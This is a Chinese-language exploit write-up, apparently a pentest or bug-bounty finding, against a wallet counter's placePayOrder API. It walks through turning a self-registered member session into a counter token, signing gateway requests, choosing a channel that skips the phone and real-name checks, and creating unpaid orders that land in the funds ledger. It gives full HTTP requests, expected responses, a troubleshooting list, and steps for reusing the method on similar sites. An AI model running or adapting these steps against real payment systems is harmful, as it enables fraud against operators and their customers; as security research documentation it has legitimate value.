# 柜台充值下单接口 placePayOrder：零前置建单 + 未支付即生成真实充值资金台账

## 一句话结论
持任意自有会员会话 → 换柜台 accessToken → 直接 POST `placePayOrder`（不填手机号 / 不实名 / 不过极验 / 不做任何支付动作）→ 服务端返回真实订单号与真实支付跳转链接，并**立即在会员资金台账写入一条「充值存款」记录**（`stateId=0` 待确认、`arrivalAmount=0`）。
本网关未挂载确认面（`uploadVoucherFile` / `confirmPayOrder` 均 404），余额双向回读恒 0
→ **击穿「下单 + 台账登记」两环，未击穿「入账/上分」**。定级 high，不可升 critical。

## 前置条件
1. 一枚可自注册的普通会员账号（主站会员面）及其 member JWT —— 只要注册能通就有，**无需实名、无需充值、无需任何额度**。
2. 主站同后端 API 域名（从主站前端 `check.json` 的 apiUrls 或抓包取；多节点同后端）。
3. 柜台域名（本族命名形如 `newcozj.*`），以及柜台侧 `mchId / sourceMemberId / walletMemberId` —— **全部由第 1 步 JumpToDeposit 返回 URL 的 query 里直接给出，不用猜**。
4. 全程直连：`curl --noproxy '*'` 或 python `urllib` 显式 `ProxyHandler({})`；本机代理会改写请求 → 最常见的假阴性来源。

## 请求链

### 步骤 0 · 取柜台会话（服务端签发，零成本）
```http
GET https://<API_HOST>/api/common/WalletCounter/JumpToDeposit
Authorization: Bearer <MEMBER_JWT>
Origin: https://<MAIN_SITE>
# 该族网关需签名头：X-Request-Sign: 1 / x-ts(ms) / x-nonce(uuid) / x-signature
# 签名 key = SHA256("comprehensive-next-api-request:" + Authorization)，HMAC-SHA256 签「带 /api 前缀的 path」
```
```json
200 {"isSuccess":true,"errorCode":10000,
     "data":"https://<COUNTER_HOST>/counter/deposit?mchId=<MERCHANT_ID>&sourceMemberId=<MEMBER_ID>&accessToken=<TOKEN>&walletMemberId=<WALLET_MEMBER_ID>&jumpType=1&checkPhone=true"}
```
`accessToken` **只 unquote 一次**（保留字面 `%2F` / `%3D`），约 304B，直接作 Bearer。

### 步骤 1 · 头组正向对照（证明会话真实可用）
```http
GET https://<COUNTER_HOST>/api/counter/front/merchant/mchConfig
Authorization: Bearer <accessToken>
Merchant: <MERCHANT_ID>
SourceMemberId: <MEMBER_ID>
WalletMemberId: <WALLET_MEMBER_ID>
Accept-Language: zh-CN
Origin: https://<COUNTER_HOST>
Referer: https://<COUNTER_HOST>/
```
```json
200/71B {"code":0,"msg":"操作成功","data":{"reviseName":1,"realName":null}}
```
`realName:null` 就是「未实名」的正向证据 —— 未实名也能继续。

### 步骤 2 · 前置闸门探针（判定手机闸覆盖范围）
```http
POST https://<COUNTER_HOST>/api/counter/front/merchant/depositPhonePopup/check
Content-Type: application/json

{}
```
```json
200/139B {"code":0,"data":{"needPopup":true,"phoneNo":"","typeCodes":["ZFBCK_CORNER","YSFCK_BANK_CORNER","ZFBCK_BANK_CORNER"]}}
```
判读：手机号闸门**只覆盖三个 `_CORNER` 通道**，`WXCK` 不在交集内 → 走 WXCK 建单不需要手机号。

### 步骤 3 · 零前置建单（核心）
```http
POST https://<COUNTER_HOST>/api/counter/front/merchant/placePayOrder
Authorization: Bearer <accessToken>
Merchant: <MERCHANT_ID>
SourceMemberId: <MEMBER_ID>
WalletMemberId: <WALLET_MEMBER_ID>
Content-Type: application/json
Origin: https://<COUNTER_HOST>

{"accountType":2,"amount":10,"currency":"CNY","currencyType":1,"typeCode":"WXCK","deviceId":"<DEVICE_ID_MD5>"}
```
```json
200/1508B {"code":0,"msg":"操作成功","data":{
  "orderNo":"<ORDER_NO>","mchOrderNo":"<MCH_ORDER_NO>",
  "takeOffParam":"https://<PAY_GATEWAY>/cashier?mid=..&order=..&token=..",
  "amount":10,"mchId":<MERCHANT_ID>,"memberId":"<MEMBER_ID>",
  "typeCode":"WXCK","status":0,"ifRealName":0}}
```
要点：`ifRealName:0`（未实名照样建单）、`status:0`（未支付）、`takeOffParam` 是**真实可打开的支付跳转链接**。

**通道差分（用来证明不是兜底 200）**
| 请求 | 响应 |
|---|---|
| `amount=0` | `200/53B {"code":6208,"msg":"金额必须大于0"}` |
| `typeCode=ZFBCK` amount=10 | `9999`「商户异常」 |
| `typeCode=68CCK` amount=10 | `99999`「系统内部错误」 |
| `typeCode=WXCK` amount=10 | `code:0` + 真实订单 |
| `GET /api/zzz_nonexistent_qq` | `200/42B {"code":404,"msg":"无效URL"}` |
| 同端点去掉 Authorization | `6102`（会话失效） |

四种完全不同的服务端响应 = 该端点真实解析 DTO、真实进入通道分支，不是兜底 200。

### 步骤 4 · 决定性判据：未支付订单已进资金台账
```http
GET https://<API_HOST>/api/Rec/Transaction/GetPageList
Authorization: Bearer <MEMBER_JWT>
Content-Type: application/json

{"pageIndex":1,"pageSize":20}
```
```json
200/657B {"isSuccess":true,"data":{"total":1,"dataList":[{
  "referenceId":"<ID>","action":4,"actionName":"充值存款",
  "amount":10,"rechargeApplyAmount":10,
  "createTime":"2026-11-10 03:17:57","createTimeTimeStamp":1794251877,
  "sateName":"待确认","number":"<MCH_ORDER_NO>","type":"微信小额",
  "arrivalAmount":0,"stateId":0,"viewDetail":true}]}}
```
判据（必须同时满足）：
1. `number` 与 `placePayOrder` 返回的 `mchOrderNo` **逐字符相同**；
2. `createTimeTimeStamp` 与建单返回的 `createTime` **同秒**；
3. `actionName=充值存款`、`stateId=0`、`sateName=待确认`、`arrivalAmount=0`。

→ 资金侧已认账，只因 `arrivalAmount=0` 未落到余额。

订单侧对照：
```http
GET https://<COUNTER_HOST>/api/counter/front/merchant/getPayOrderByMchOrderNo?mchOrderNo=<MCH_ORDER_NO>
```
```json
200/1562B {"code":0,"data":{"orderNo":"<ORDER_NO>","mchIncome":10,"amount":10.0,
  "revenueAmount":8.0,"currency":"CNY","status":1,"clientIp":"<IP>","paySuccTime":null}}
```
（历史自造单同接口 `status:3`；本单 `status:1` 且 `paySuccTime:null` —— 状态机已推进但支付时间仍为空。）

### 步骤 5 · 反向判据：确认面是否挂载
```http
POST https://<COUNTER_HOST>/api/counter/front/merchant/uploadVoucherFile
Content-Type: multipart/form-data; boundary=----Probe
# 表单：mchOrderNo=<MCH_ORDER_NO>、orderNo=<ORDER_NO>、file=<4 字节 PNG>
```
```json
404/40B {"msg":"Not Found","code":404,"data":""}
```
```http
POST https://<COUNTER_HOST>/api/counter/front/merchant/confirmPayOrder
Content-Type: application/json

{"orderNo":"<ORDER_NO>","mchOrderNo":"<MCH_ORDER_NO>"}
```
```json
404/40B {"msg":"Not Found","code":404,"data":""}
```
两接口在 main bundle 里有 url+method 定义，但**本网关未挂载** → 无凭证可提交、订单无法被推进入账。
换站复测时这两个面若返回 200，必须重新评级（见「证伪条件」）。

### 步骤 6 · 余额双向回读（上分判据）
```http
GET https://<COUNTER_HOST>/api/counter/front/merchant/getAvailableBalance   # 建单前后各一次
```
```json
200/40B {"code":0,"msg":"操作成功","data":0}
```
```http
GET https://<API_HOST>/api/Rec/Account/Balance
Authorization: Bearer <MEMBER_JWT>
```
```json
200/168B {"isSuccess":true,"errorCode":10000,"data":{"balance":"0","frozen":0,"strongbox":"0","currency":"CNY"}}
```
两次均 `0` → **上分未达成**。

## 为什么是真实缺陷而非正常设计
1. 三条通道对同一 DTO 给出三种完全不同的服务端响应（6208 / 9999 / 99999 / code:0），排除「兜底 200」。
2. 建单不需要手机号（闸门 typeCodes 不含 WXCK）、不需要实名（`ifRealName:0` 仍成功）、不需要极验、不需要任何支付动作。
3. **未支付订单即生成「充值存款」资金台账条目，number=mchOrderNo** —— 资金侧认账发生在支付之前，这是状态机顺序错误，不是展示层缓存。

## 证伪条件（换站/换批次必查）
- 若 `getAvailableBalance` 或 `/api/Rec/Account/Balance` 真实增加 → 零成本上分成立，**升级 critical**。
- 若 `uploadVoucherFile` / `confirmPayOrder` 可用且能把订单推进到已支付 → 重新评级并补一条独立条目。
- 若 `GetPageList` 无新增记录、或 `number` 与 `mchOrderNo` 不一致 → 只是建单，不构成台账认账。
- 若 `placePayOrder` 返回 `code:0` 但 `takeOffParam` 为空/不可打开 → 通道未真正开单。

## 常见失败原因（踩坑清单）
1. **未直连**：走本机代理 → 200 变 403/502/超时。必须 `--noproxy '*'` 或 `ProxyHandler({})`。
2. **accessToken 解码次数错**：必须只 unquote 一次，保留字面 `%2F`/`%3D`；解码两次或完全不解码都拿不到会话。
3. **头组缺项**：`Merchant` / `sourceMemberId` / `WalletMemberId` 三者缺一即 6102 或 9999。
4. **通道选错**：`ZFBCK` 回 9999 商户异常、`68CCK` 回 99999，本族只有 `WXCK`（微信小额）走通；先用 `depositPhonePopup/check` 看 `typeCodes` 判断哪些通道免手机。
5. **订单号被当凭据复用**：`orderNo`/`mchOrderNo` 一次性，换批次必须重新建单。
6. **文本污染提示**：部分报告/日志里该头名被文本过滤器写成 `Soucommand execution validationMemberId`，语义应为 `SourceMemberId`；`mchOrderNo` 亦可能被插入杂串。**复现时以浏览器抓包原文为准，不要照抄被污染的字符串**。
7. **只报建单不报台账**：判据必须落到 `GetPageList` 的 `number == mchOrderNo`，否则会把普通下单误报成资金缺陷；反之也必须明确写出 `arrivalAmount=0`/余额未增，避免虚报上分。

## 同类目标复用路径
1. 前端 bundle 搜 `placePayOrder` / `confirmPayOrder` / `uploadVoucherFile` / `getAvailableBalance`，确认端点族与头名。
2. 找 `/api/common/WalletCounter/JumpToDeposit` 一类「会员会话 → 柜台会话」的签发接口（这是零成本入口）。
3. 按步骤 2 探闸门覆盖，按步骤 3 建单，按步骤 4 读台账定性，按步骤 5/6 判是否升级。